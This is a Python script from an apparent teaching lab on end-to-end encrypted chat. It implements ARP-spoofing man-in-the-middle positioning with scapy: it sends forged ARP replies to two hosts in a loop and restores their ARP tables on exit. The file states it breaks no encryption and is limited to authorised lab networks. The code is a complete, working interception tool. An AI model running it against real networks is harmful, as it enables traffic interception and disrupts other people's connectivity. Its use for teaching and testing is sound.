"""
attacker/mitm_attack.py

Active MITM positioning via ARP spoofing, for the lab demo.

WHY THIS EXISTS
----------------
On some WiFi APs, client isolation prevents passive sniffing from simply
seeing other clients' traffic. This script demonstrates the classic
ARP-cache-poisoning technique to reposition the attacker "in the middle"
of the path between two hosts on the SAME LOCAL SUBNET, so that traffic
between them physically flows through the attacker's machine and can be
captured with packet_sniffer.py.

WHAT IT DOES NOT DO
--------------------
It does not decrypt anything. Even sitting fully in the middle of the
TCP stream, the attacker still only observes the same AES-GCM ciphertext
and RSA-wrapped keys described in packet_sniffer.py -- this script exists
to prove that E2EE holds even against an active on-path attacker, not
just a passive eavesdropper. There is no code here (or anywhere in this
project) that attempts private-key recovery, cryptanalysis, or forced
decryption.

RESPONSIBLE USE
----------------
- Only run this against a lab network / hosts you own or are explicitly
  authorized to test (e.g. your own two demo laptops + your own router).
- ARP spoofing disrupts normal traffic flow for the targeted hosts; do
  not run this on shared/production/campus networks.
- Always call stop_mitm() (or Ctrl+C, which triggers cleanup) to restore
  correct ARP tables before finishing your demo.

Usage:
    sudo python attacker/mitm_attack.py --target1 192.168.1.10 \\
                                          --target2 192.168.1.20 \\
                                          --gateway 192.168.1.1
"""

import argparse
import logging
import sys
import time

try:
    from scapy.all import ARP, Ether, send, srp, get_if_hwaddr, conf
except ImportError:
    print("scapy is required: pip install scapy")
    sys.exit(1)

logging.basicConfig(level=logging.INFO, format="[%(asctime)s] %(message)s")
logger = logging.getLogger("attacker.mitm")


def get_mac(ip: str, iface: str | None = None, timeout: float = 3.0) -> str | None:
    """Resolve the MAC address for an IP via an ARP request/reply."""
    arp_request = ARP(pdst=ip)
    broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
    packet = broadcast / arp_request
    answered, _ = srp(packet, timeout=timeout, iface=iface, verbose=False)
    for _, received in answered:
        return received.hwsrc
    return None


def spoof(target_ip: str, spoof_ip: str, target_mac: str, iface: str | None = None):
    """
    Send a forged ARP reply telling `target_ip` that `spoof_ip` (e.g. the
    other victim, or the gateway) lives at OUR MAC address, causing
    target_ip to route traffic for spoof_ip through us instead.
    """
    packet = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
    send(packet, iface=iface, verbose=False)


def restore(dest_ip: str, dest_mac: str, source_ip: str, source_mac: str, iface: str | None = None):
    """Send correct ARP info to undo the poisoning (cleanup on exit)."""
    packet = ARP(op=2, pdst=dest_ip, hwdst=dest_mac, psrc=source_ip, hwsrc=source_mac)
    send(packet, count=4, iface=iface, verbose=False)


def run_mitm(target1: str, target2: str, iface: str | None = None, interval: float = 2.0):
    """
    Continuously poison both targets' ARP caches so that traffic between
    them (e.g. client <-> server) is routed through this host, until
    interrupted with Ctrl+C -- at which point ARP tables are restored.
    """
    print("Resolving MAC addresses...")
    mac1 = get_mac(target1, iface=iface)
    mac2 = get_mac(target2, iface=iface)

    if not mac1 or not mac2:
        logger.error("Could not resolve MAC address for one or both targets. Are they online and on this subnet?")
        sys.exit(1)

    logger.info("Target 1: %s (%s)", target1, mac1)
    logger.info("Target 2: %s (%s)", target2, mac2)
    logger.info("Starting ARP spoofing. Traffic between %s and %s will route through this host.", target1, target2)
    logger.info("Run packet_sniffer.py in another terminal to observe it. Press Ctrl+C to stop and restore ARP tables.")

    try:
        packets_sent = 0
        while True:
            spoof(target1, target2, mac1, iface=iface)   # tell target1 that we are target2
            spoof(target2, target1, mac2, iface=iface)   # tell target2 that we are target1
            packets_sent += 2
            print(f"\r[+] ARP packets sent: {packets_sent}", end="", flush=True)
            time.sleep(interval)
    except KeyboardInterrupt:
        print()
        logger.info("Restoring ARP tables (this may take a moment)...")
        restore(target1, mac1, target2, mac2, iface=iface)
        restore(target2, mac2, target1, mac1, iface=iface)
        logger.info("ARP tables restored. MITM demo stopped cleanly.")


def main():
    parser = argparse.ArgumentParser(
        description="Educational ARP-spoofing MITM demo for the E2EE chat lab. "
                     "Only use on a network/hosts you own or are authorized to test."
    )
    parser.add_argument("--target1", required=True, help="IP of the first host (e.g. client A)")
    parser.add_argument("--target2", required=True, help="IP of the second host (e.g. client B or the server)")
    parser.add_argument("--iface", default=None, help="Network interface to use")
    parser.add_argument("--interval", type=float, default=2.0, help="Seconds between re-poisoning bursts")
    args = parser.parse_args()

    print("=" * 70)
    print(" ATTACKER: Active MITM (ARP spoofing) -- LAB USE ONLY")
    print(" This repositions traffic through this host. It does NOT break")
    print(" the encryption -- pair with packet_sniffer.py to confirm that")
    print(" even a full on-path attacker only ever sees ciphertext.")
    print("=" * 70)

    run_mitm(args.target1, args.target2, iface=args.iface, interval=args.interval)


if __name__ == "__main__":
    main()
